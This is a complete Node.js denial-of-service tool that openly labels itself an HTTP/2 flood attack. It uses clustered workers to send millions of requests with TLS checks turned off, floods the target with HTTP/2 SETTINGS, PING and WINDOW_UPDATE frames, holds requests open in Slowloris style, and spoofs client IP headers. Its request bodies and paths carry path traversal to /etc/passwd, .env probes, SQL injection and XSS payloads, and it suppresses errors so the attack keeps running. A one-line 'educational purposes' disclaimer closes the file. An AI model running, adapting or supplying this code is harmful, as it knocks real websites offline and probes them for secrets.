const http2 = require('http2');
const tls = require('tls');
const crypto = require('crypto');
const { Worker, isMainThread, parentPort, workerData } = require('worker_threads');
const cluster = require('cluster');
const os = require('os');
const net = require('net');
const dns = require('dns');
const { v4: uuidv4 } = require('uuid');

// ==================== KONFIGURASI HTTP FLOOD ATTACK ====================
const HTTP_FLOOD_CONFIG = {
    // Target Configuration
    TARGET_HOSTS: [],
    TARGET_IPS: [], // Will be resolved dynamically
    TARGET_PORT: 443,
    
    // Attack Intensity
    TOTAL_REQUESTS_TARGET: 10000000, // 10 juta request
    DURATION_SECONDS: 300,
    REQUIRED_RPS: 33334, // Requests per second
    
    // HTTP/2 & HTTP/3 Optimization
    MAX_CONCURRENT_STREAMS: 10000,
    MAX_SESSIONS_PER_WORKER: 500,
    HTTP2_PRIORITY_STREAMS: true,
    HTTP2_WINDOW_UPDATE_FLOOD: true,
    
    // Connection Pool
    CONNECTION_POOL_SIZE: 10000,
    KEEP_ALIVE_TIMEOUT: 60000,
    SOCKET_REUSE: true,
    
    // TLS Bypass
    TLS_SESSION_CACHE_SIZE: 10000,
    TLS_TICKET_KEYS_ROTATION: true,
    SNI_SPOOFING: true,
    
    // Worker Configuration
    WORKER_PROCESSES: Math.min(64, os.cpus().length * 8),
    WORKER_THREADS: 32,
    REQUESTS_PER_THREAD: 10000,
    
    // Evasion Settings
    USER_AGENT_ROTATION_INTERVAL: 100,
    IP_SPOOFING: true,
    COOKIE_INJECTION: true,
    REFERER_SPOOFING: true,
    
    // Attack Modes
    ENABLE_SLOW_HEADERS: true,
    ENABLE_CHUNKED_ENCODING: true,
    ENABLE_KEEP_ALIVE_FLOOD: true,
    ENABLE_RANGE_REQUEST_ATTACK: true,
    
    // Monitoring
    STATS_INTERVAL_MS: 5000,
    AUTO_ADJUST_RATE: true
};

// ==================== MALICIOUS HTTP/2 IMPLEMENTATION ====================
class HTTP2FloodEngine {
    constructor(workerId, threadId) {
        this.workerId = workerId;
        this.threadId = threadId;
        this.sessionPool = [];
        this.requestCounter = 0;
        this.successCounter = 0;
        this.errorCounter = 0;
        this.activeStreams = new Set();
        this.lastRateAdjustment = Date.now();
        this.currentRPS = HTTP_FLOOD_CONFIG.REQUIRED_RPS / HTTP_FLOOD_CONFIG.WORKER_PROCESSES;
        
        // Initialize connection pool
        this.initConnectionPool();
    }
    
    async initConnectionPool() {
        // Resolve target IPs
        await this.resolveTargetIPs();
        
        // Create multiple HTTP/2 sessions
        for (let i = 0; i < HTTP_FLOOD_CONFIG.MAX_SESSIONS_PER_WORKER; i++) {
            this.createHTTP2Session();
            await this.delay(10); // Stagger connections
        }
    }
    
    async resolveTargetIPs() {
        const promises = HTTP_FLOOD_CONFIG.TARGET_HOSTS.map(host => 
            new Promise((resolve) => {
                dns.resolve4(host, (err, addresses) => {
                    if (!err && addresses) {
                        HTTP_FLOOD_CONFIG.TARGET_IPS.push(...addresses);
                    }
                    resolve();
                });
            })
        );
        
        await Promise.all(promises);
        
        // Add random IPs for IP rotation
        for (let i = 0; i < 50; i++) {
            HTTP_FLOOD_CONFIG.TARGET_IPS.push(this.generateRandomIP());
        }
    }
    
    createHTTP2Session() {
        try {
            const targetIP = HTTP_FLOOD_CONFIG.TARGET_IPS[
                Math.floor(Math.random() * HTTP_FLOOD_CONFIG.TARGET_IPS.length)
            ];
            
            const tlsSocket = tls.connect({
                host: targetIP,
                port: HTTP_FLOOD_CONFIG.TARGET_PORT,
                servername: HTTP_FLOOD_CONFIG.TARGET_HOSTS[0],
                ALPNProtocols: ['h2', 'http/1.1'],
                ciphers: [
                    'TLS_AES_256_GCM_SHA384',
                    'TLS_CHACHA20_POLY1305_SHA256',
                    'TLS_AES_128_GCM_SHA256',
                    'ECDHE-ECDSA-AES256-GCM-SHA384',
                    'ECDHE-RSA-AES256-GCM-SHA384'
                ].join(':'),
                secureProtocol: 'TLSv1_2_method',
                secureOptions: 
                    crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
                    crypto.constants.SSL_OP_LEGACY_SERVER_CONNECT |
                    crypto.constants.SSL_OP_NO_TICKET,
                session: Math.random() > 0.5 ? crypto.randomBytes(32) : undefined,
                timeout: 3000,
                rejectUnauthorized: false
            });
            
            tlsSocket.on('secureConnect', () => {
                const session = http2.connect(`https://${targetIP}`, {
                    createConnection: () => tlsSocket,
                    settings: {
                        headerTableSize: 65536,
                        enablePush: false,
                        initialWindowSize: 6291456,
                        maxFrameSize: 16384,
                        maxConcurrentStreams: HTTP_FLOOD_CONFIG.MAX_CONCURRENT_STREAMS,
                        maxHeaderListSize: 262144
                    }
                });
                
                session.on('error', () => {});
                session.on('close', () => this.createHTTP2Session());
                
                this.sessionPool.push(session);
                this.setupSessionAttack(session);
            });
            
            tlsSocket.on('error', () => setTimeout(() => this.createHTTP2Session(), 1000));
            
        } catch (error) {
            setTimeout(() => this.createHTTP2Session(), 100);
        }
    }
    
    setupSessionAttack(session) {
        // Send SETTINGS flood
        setInterval(() => {
            try {
                session.settings({ 
                    maxConcurrentStreams: Math.floor(Math.random() * 10000) + 1000 
                });
            } catch (e) {}
        }, 100);
        
        // Send PING flood
        setInterval(() => {
            try {
                session.ping((err, duration, payload) => {});
            } catch (e) {}
        }, 50);
        
        // Send WINDOW_UPDATE flood
        setInterval(() => {
            try {
                for (let i = 0; i < 10; i++) {
                    session.windowUpdate({
                        stream: Math.floor(Math.random() * 1000),
                        amount: 1 // Minimal window update to waste resources
                    });
                }
            } catch (e) {}
        }, 200);
    }
    
    generateHTTP2FloodRequest(session) {
        const requestId = uuidv4();
        const path = this.generateMaliciousPath();
        
        try {
            const req = session.request({
                ':method': this.getRandomMethod(),
                ':path': path,
                ':authority': HTTP_FLOOD_CONFIG.TARGET_HOSTS[0],
                ':scheme': 'https',
                ...this.generateMaliciousHeaders()
            });
            
            this.activeStreams.add(req);
            
            // Send malicious body for POST/PUT
            if (req.method === 'POST' || req.method === 'PUT') {
                req.write(this.generateMaliciousBody());
            }
            
            // Don't end the request immediately (Slowloris style)
            if (HTTP_FLOOD_CONFIG.ENABLE_SLOW_HEADERS) {
                setTimeout(() => {
                    try {
                        req.end();
                    } catch (e) {}
                }, Math.random() * 5000 + 1000);
            } else {
                req.end();
            }
            
            req.on('response', (headers) => {
                this.successCounter++;
                this.requestCounter++;
                
                // Consume response data slowly
                req.setEncoding('utf8');
                req.on('data', (chunk) => {
                    // Slowly read data to keep connection busy
                });
                
                req.on('end', () => {
                    this.activeStreams.delete(req);
                });
            });
            
            req.on('error', () => {
                this.errorCounter++;
                this.requestCounter++;
                this.activeStreams.delete(req);
                
                // Create new session if too many errors
                if (this.errorCounter % 100 === 0) {
                    this.createHTTP2Session();
                }
            });
            
            req.setTimeout(30000, () => {
                try { req.close(); } catch (e) {}
                this.activeStreams.delete(req);
            });
            
        } catch (error) {
            this.errorCounter++;
        }
    }
    
    generateMaliciousPath() {
        const paths = [
            '/', '/api/', '/wp-admin/', '/admin/', '/phpmyadmin/',
            '/api/v1/users', '/api/v2/products', '/graphql',
            '/search?q=' + crypto.randomBytes(20).toString('hex'),
            '/upload', '/download', '/login', '/register',
            '/checkout', '/payment', '/cart',
            '/.env', '/config.json', '/package.json',
            '/' + crypto.randomBytes(10).toString('hex') + '.php',
            '/api/' + crypto.randomBytes(8).toString('hex') + '/data'
        ];
        
        // Add path traversal attempts
        if (Math.random() > 0.7) {
            const depth = Math.floor(Math.random() * 10) + 5;
            return '/'.repeat(depth) + 'etc/passwd';
        }
        
        // Add long parameters
        if (Math.random() > 0.5) {
            const params = new URLSearchParams();
            for (let i = 0; i < Math.floor(Math.random() * 50) + 10; i++) {
                params.append(crypto.randomBytes(5).toString('hex'), 
                             crypto.randomBytes(100).toString('hex'));
            }
            return paths[Math.floor(Math.random() * paths.length)] + '?' + params.toString();
        }
        
        return paths[Math.floor(Math.random() * paths.length)];
    }
    
    getRandomMethod() {
        const methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS'];
        return methods[Math.floor(Math.random() * methods.length)];
    }
    
    generateMaliciousHeaders() {
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'
        ];
        
        return {
            'user-agent': userAgents[Math.floor(Math.random() * userAgents.length)],
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'accept-encoding': 'gzip, deflate, br',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'connection': 'keep-alive',
            'upgrade-insecure-requests': '1',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'cross-site',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'dnt': '1',
            'x-requested-with': 'XMLHttpRequest',
            'x-forwarded-for': this.generateRandomIP(),
            'x-real-ip': this.generateRandomIP(),
            'cf-connecting-ip': this.generateRandomIP(),
            'true-client-ip': this.generateRandomIP(),
            'referer': `https://${crypto.randomBytes(8).toString('hex')}.com/`,
            'origin': `https://${HTTP_FLOOD_CONFIG.TARGET_HOSTS[0]}`,
            'content-type': 'application/json',
            'cookie': this.generateMaliciousCookies()
        };
    }
    
    generateMaliciousBody() {
        const bodyTypes = [
            // JSON Bomb
            () => JSON.stringify({ data: 'x'.repeat(100000) }),
            
            // Large array
            () => JSON.stringify({ items: Array(10000).fill(0).map((_, i) => ({ id: i, data: crypto.randomBytes(100).toString('hex') })) }),
            
            // Deeply nested
            () => {
                let obj = { level1: {} };
                let current = obj.level1;
                for (let i = 2; i <= 100; i++) {
                    current[`level${i}`] = {};
                    current = current[`level${i}`];
                }
                return JSON.stringify(obj);
            },
            
            // SQL injection patterns
            () => JSON.stringify({ query: `SELECT * FROM users WHERE '1'='1' ${"OR '1'='1' ".repeat(50)}` }),
            
            // XSS payload
            () => JSON.stringify({ content: `<script>${'document.cookie="attack=1";'.repeat(100)}</script>` })
        ];
        
        return bodyTypes[Math.floor(Math.random() * bodyTypes.length)]();
    }
    
    generateMaliciousCookies() {
        const cookies = [];
        const cookieCount = Math.floor(Math.random() * 20) + 5;
        
        for (let i = 0; i < cookieCount; i++) {
            const name = crypto.randomBytes(8).toString('hex');
            const value = crypto.randomBytes(32).toString('hex');
            cookies.push(`${name}=${value}`);
        }
        
        // Add malicious cookie patterns
        cookies.push('session=' + crypto.randomBytes(64).toString('hex'));
        cookies.push('token=' + crypto.randomBytes(128).toString('hex'));
        cookies.push('csrf_token=' + crypto.randomBytes(32).toString('hex'));
        
        return cookies.join('; ');
    }
    
    generateRandomIP() {
        return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    }
    
    async startFlood() {
        console.log(`[Worker ${this.workerId}-${this.threadId}] Starting HTTP/2 Flood Attack`);
        
        const startTime = Date.now();
        const endTime = startTime + (HTTP_FLOOD_CONFIG.DURATION_SECONDS * 1000);
        
        while (Date.now() < endTime) {
            const batchSize = Math.min(100, Math.ceil(this.currentRPS / 10));
            
            // Send batch of requests
            for (let i = 0; i < batchSize; i++) {
                if (this.sessionPool.length > 0) {
                    const session = this.sessionPool[
                        Math.floor(Math.random() * this.sessionPool.length)
                    ];
                    this.generateHTTP2FloodRequest(session);
                }
            }
            
            // Adaptive rate adjustment
            if (Date.now() - this.lastRateAdjustment > 10000) {
                this.adjustAttackRate();
                this.lastRateAdjustment = Date.now();
            }
            
            // Create more sessions if needed
            if (this.sessionPool.length < HTTP_FLOOD_CONFIG.MAX_SESSIONS_PER_WORKER / 2) {
                this.createHTTP2Session();
            }
            
            // Small delay to prevent event loop blocking
            await this.delay(Math.max(1, 1000 / this.currentRPS));
        }
        
        return {
            requests: this.requestCounter,
            success: this.successCounter,
            errors: this.errorCounter,
            activeStreams: this.activeStreams.size
        };
    }
    
    adjustAttackRate() {
        const successRate = this.successCounter / (this.requestCounter || 1);
        
        if (successRate > 0.8) {
            // Increase rate if successful
            this.currentRPS *= 1.2;
        } else if (successRate < 0.3) {
            // Decrease rate if many errors
            this.currentRPS *= 0.7;
            
            // Create new sessions
            for (let i = 0; i < 5; i++) {
                this.createHTTP2Session();
            }
        }
    }
    
    delay(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }
}

// ==================== CLUSTER MANAGEMENT ====================
if (cluster.isMaster && isMainThread) {
    console.log('🔥🚀 HTTP/2 FLOOD ATTACK INITIATED 🚀🔥');
    console.log('='.repeat(60));
    console.log(`🎯 Target: ${HTTP_FLOOD_CONFIG.TARGET_HOSTS[0]}`);
    console.log(`⏱️  Duration: ${HTTP_FLOOD_CONFIG.DURATION_SECONDS} seconds`);
    console.log(`🎯 Target Requests: ${HTTP_FLOOD_CONFIG.TOTAL_REQUESTS_TARGET.toLocaleString()}`);
    console.log(`⚡ Required RPS: ${HTTP_FLOOD_CONFIG.REQUIRED_RPS}`);
    console.log(`👥 Worker Processes: ${HTTP_FLOOD_CONFIG.WORKER_PROCESSES}`);
    console.log(`🧵 Threads per Worker: ${HTTP_FLOOD_CONFIG.WORKER_THREADS}`);
    console.log(`🔥 Max Sessions: ${HTTP_FLOOD_CONFIG.MAX_SESSIONS_PER_WORKER}`);
    console.log(`📈 Max Streams: ${HTTP_FLOOD_CONFIG.MAX_CONCURRENT_STREAMS}`);
    console.log('='.repeat(60));
    console.log('🚀 Starting attack in 3 seconds...');
    
    setTimeout(() => {
        // Fork worker processes
        for (let i = 0; i < HTTP_FLOOD_CONFIG.WORKER_PROCESSES; i++) {
            cluster.fork({ 
                WORKER_ID: i,
                REQUESTS_TARGET: Math.ceil(HTTP_FLOOD_CONFIG.TOTAL_REQUESTS_TARGET / HTTP_FLOOD_CONFIG.WORKER_PROCESSES)
            });
        }
        
        let totalRequests = 0;
        let startTime = Date.now();
        
        // Monitor progress
        setInterval(() => {
            const elapsed = (Date.now() - startTime) / 1000;
            const currentRPS = totalRequests / elapsed;
            const progress = (totalRequests / HTTP_FLOOD_CONFIG.TOTAL_REQUESTS_TARGET) * 100;
            
            console.log(`\n📊 ATTACK PROGRESS:`);
            console.log(`⏱️  Elapsed: ${elapsed.toFixed(1)}s`);
            console.log(`📈 Requests: ${totalRequests.toLocaleString()}`);
            console.log(`⚡ Current RPS: ${currentRPS.toFixed(2)}`);
            console.log(`🎯 Progress: ${progress.toFixed(2)}%`);
            console.log(`📊 Required RPS for target: ${((HTTP_FLOOD_CONFIG.TOTAL_REQUESTS_TARGET - totalRequests) / (HTTP_FLOOD_CONFIG.DURATION_SECONDS - elapsed)).toFixed(2)}`);
        }, HTTP_FLOOD_CONFIG.STATS_INTERVAL_MS);
        
    }, 3000);
    
} else {
    // Worker process
    const workerId = parseInt(process.env.WORKER_ID) || 0;
    
    // Create worker threads
    const threads = [];
    const requestsPerThread = Math.ceil(process.env.REQUESTS_TARGET / HTTP_FLOOD_CONFIG.WORKER_THREADS);
    
    for (let i = 0; i < HTTP_FLOOD_CONFIG.WORKER_THREADS; i++) {
        const worker = new Worker(__filename, {
            workerData: {
                workerId: workerId,
                threadId: i,
                requestsTarget: requestsPerThread
            }
        });
        
        worker.on('message', (stats) => {
            process.send({ type: 'stats', data: stats });
        });
        
        threads.push(worker);
    }
    
    // Thread execution
    if (!isMainThread && parentPort) {
        const { workerId, threadId, requestsTarget } = workerData;
        
        const floodEngine = new HTTP2FloodEngine(workerId, threadId);
        
        setTimeout(async () => {
            const results = await floodEngine.startFlood();
            parentPort.postMessage(results);
            process.exit(0);
        }, 1000);
    }
}

// ==================== ATTACK OPTIMIZATIONS ====================
process.on('uncaughtException', (err) => {
    // Suppress all errors to continue attack
});

process.on('unhandledRejection', (reason, promise) => {
    // Suppress all promise rejections
});

// Increase system limits
process.setMaxListeners(1000);
require('events').EventEmitter.defaultMaxListeners = 1000;

console.log('⚠️ WARNING: This tool is for educational purposes only. Misuse is illegal.');